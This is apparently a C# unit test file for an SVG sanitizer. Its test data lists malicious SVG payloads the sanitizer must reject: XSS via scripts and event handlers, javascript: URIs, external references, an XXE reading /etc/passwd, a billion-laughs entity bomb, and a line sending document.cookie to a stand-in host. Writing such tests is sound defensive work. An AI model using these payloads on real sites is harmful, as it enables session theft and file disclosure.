using System.Text;
using Sitio.Application.Imagenes;

namespace Sitio.Application.Tests;

/// <summary>API-069 / API-028: el sanitizador de SVG rechaza lo peligroso y re-serializa lo válido.</summary>
public class SanitizadorSvgTests
{
    private const string Abre = "<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" viewBox=\"0 0 100 100\">";

    private static SvgSanitizado Sanitizar(string svg) => SanitizadorSvg.Sanitizar(Encoding.UTF8.GetBytes(svg));

    [Theory]
    [InlineData("script", Abre + "<script>alert(document.cookie)</script><circle r=\"10\"/></svg>")]
    [InlineData("script en CDATA", Abre + "<script type=\"text/ecmascript\"><![CDATA[fetch('https://evil.test/'+document.cookie)]]></script></svg>")]
    [InlineData("script XHTML", Abre + "<html:script xmlns:html=\"http://www.w3.org/1999/xhtml\">alert(1)</html:script></svg>")]
    [InlineData("onload", "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"><rect width=\"10\" height=\"10\"/></svg>")]
    [InlineData("onclick", Abre + "<rect width=\"10\" height=\"10\" onclick=\"alert(1)\"/></svg>")]
    [InlineData("ONMOUSEOVER", Abre + "<rect width=\"10\" height=\"10\" ONMOUSEOVER=\"alert(1)\"/></svg>")]
    [InlineData("foreignObject", Abre + "<foreignObject width=\"100\" height=\"100\"><div xmlns=\"http://www.w3.org/1999/xhtml\"><img src=\"x\" onerror=\"alert(1)\"/></div></foreignObject></svg>")]
    [InlineData("xlink:href externo", Abre + "<use xlink:href=\"https://evil.test/sprite.svg#logo\"/></svg>")]
    [InlineData("href externo", Abre + "<use href=\"//evil.test/a.svg#x\"/></svg>")]
    [InlineData("javascript: en href", Abre + "<use xlink:href=\"javascript:alert(1)\"/></svg>")]
    [InlineData("javascript: en atributo", Abre + "<rect width=\"10\" height=\"10\" fill=\"java&#x09;script:alert(1)\"/></svg>")]
    [InlineData("<a> con javascript:", Abre + "<a xlink:href=\"javascript:alert(1)\"><rect width=\"10\" height=\"10\"/></a></svg>")]
    [InlineData("url() externa en style", Abre + "<rect width=\"10\" height=\"10\" style=\"fill:url(https://evil.test/p.svg#g)\"/></svg>")]
    [InlineData("url() externa en fill", Abre + "<rect width=\"10\" height=\"10\" fill=\"url('http://evil.test/x')\"/></svg>")]
    [InlineData("@import en <style>", Abre + "<style>@import url(https://evil.test/x.css);</style></svg>")]
    [InlineData("escape CSS", Abre + "<rect width=\"10\" height=\"10\" style=\"fill:\\75rl(https://evil.test)\"/></svg>")]
    [InlineData("<image> externo", Abre + "<image href=\"https://evil.test/track.png\" width=\"10\" height=\"10\"/></svg>")]
    [InlineData("<animate> que cambia href", Abre + "<animate attributeName=\"href\" values=\"javascript:alert(1)\"/></svg>")]
    [InlineData("XXE", "<?xml version=\"1.0\"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><svg xmlns=\"http://www.w3.org/2000/svg\"><text>&xxe;</text></svg>")]
    [InlineData("billion laughs", "<!DOCTYPE lolz [<!ENTITY lol \"lol\"><!ENTITY lol2 \"&lol;&lol;&lol;&lol;\">]><svg xmlns=\"http://www.w3.org/2000/svg\"><text>&lol2;</text></svg>")]
    [InlineData("DOCTYPE externo", "<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\"><svg xmlns=\"http://www.w3.org/2000/svg\"/>")]
    public void Malicious_svg_is_rejected(string caso, string svg)
    {
        var resultado = Sanitizar(svg);

        Assert.False(resultado.Valido, caso);
        Assert.Equal(SanitizadorSvg.SvgInseguro, resultado.Codigo);
        Assert.Null(resultado.Contenido);
        Assert.False(string.IsNullOrWhiteSpace(resultado.Mensaje));
    }

    [Theory]
    [InlineData("<svg><rect/></svg>")]                                   // sin el espacio de nombres SVG
    [InlineData("<svg xmlns=\"http://www.w3.org/2000/svg\"><rect></svg>")] // mal formado
    [InlineData("<html xmlns=\"http://www.w3.org/1999/xhtml\"/>")]        // no es SVG
    public void Invalid_svg_returns_svg_invalido(string svg) =>
        Assert.Equal(SanitizadorSvg.SvgInvalido, Sanitizar(svg).Codigo);

    [Fact]
    public void Valid_svg_is_reserialized_without_comments_metadata_or_editor_data()
    {
        var svg = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!-- Generado con Inkscape -->\n" +
            "<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" " +
            "xmlns:inkscape=\"http://www.inkscape.org/namespaces/inkscape\" xmlns:sodipodi=\"http://sodipodi.sourceforge.net/DTD/sodipodi-0.dtd\" " +
            "width=\"200\" height=\"100\" viewBox=\"0 0 200 100\" inkscape:version=\"1.3\" data-name=\"Capa 1\">" +
            "<sodipodi:namedview id=\"vista\"/><metadata><rdf:RDF xmlns:rdf=\"http://www.w3.org/1999/02/22-rdf-syntax-ns#\"/></metadata>" +
            "<title>Florería Luna</title>" +
            "<defs><linearGradient id=\"g\"><stop offset=\"0\" stop-color=\"#ff0066\"/><stop offset=\"1\" stop-color=\"#0f8f6f\"/></linearGradient>" +
            "<path id=\"p\" d=\"M0 0 L10 10\"/></defs>" +
            "<rect width=\"200\" height=\"100\" rx=\"8\" fill=\"url(#g)\" style=\"stroke: url('#g'); stroke-width: 2\"/>" +
            "<use xlink:href=\"#p\" transform=\"translate(10 10)\"/><use href=\"#p\"/>" +
            "<text x=\"10\" y=\"60\" font-family=\"Georgia\" font-size=\"24\">Luna &amp; Sol</text></svg>";

        var resultado = Sanitizar(svg);

        Assert.True(resultado.Valido, resultado.Mensaje);
        var limpio = Encoding.UTF8.GetString(resultado.Contenido!);
        Assert.DoesNotContain("<!--", limpio, StringComparison.Ordinal);
        Assert.DoesNotContain("metadata", limpio, StringComparison.Ordinal);
        Assert.DoesNotContain("inkscape", limpio, StringComparison.Ordinal);
        Assert.DoesNotContain("sodipodi", limpio, StringComparison.Ordinal);
        Assert.DoesNotContain("data-name", limpio, StringComparison.Ordinal);
        Assert.Contains("fill=\"url(#g)\"", limpio, StringComparison.Ordinal);
        Assert.Contains("xlink:href=\"#p\"", limpio, StringComparison.Ordinal);
        Assert.Contains("Luna &amp; Sol", limpio, StringComparison.Ordinal);
        Assert.Contains("<title>Florería Luna</title>", limpio, StringComparison.Ordinal);
        Assert.StartsWith("<?xml", limpio, StringComparison.Ordinal);

        // Lo limpio vuelve a pasar el sanitizador idéntico.
        Assert.Equal(resultado.Contenido, SanitizadorSvg.Sanitizar(resultado.Contenido!).Contenido);
    }

    [Theory]
    [InlineData("<svg/>", true)]
    [InlineData("\uFEFF  \n<?xml version=\"1.0\"?><svg/>", true)]
    [InlineData("GIF89a", false)]
    [InlineData("", false)]
    public void PareceSvg_checks_the_first_character(string texto, bool esperado) =>
        Assert.Equal(esperado, SanitizadorSvg.PareceSvg(Encoding.UTF8.GetBytes(texto)));
}
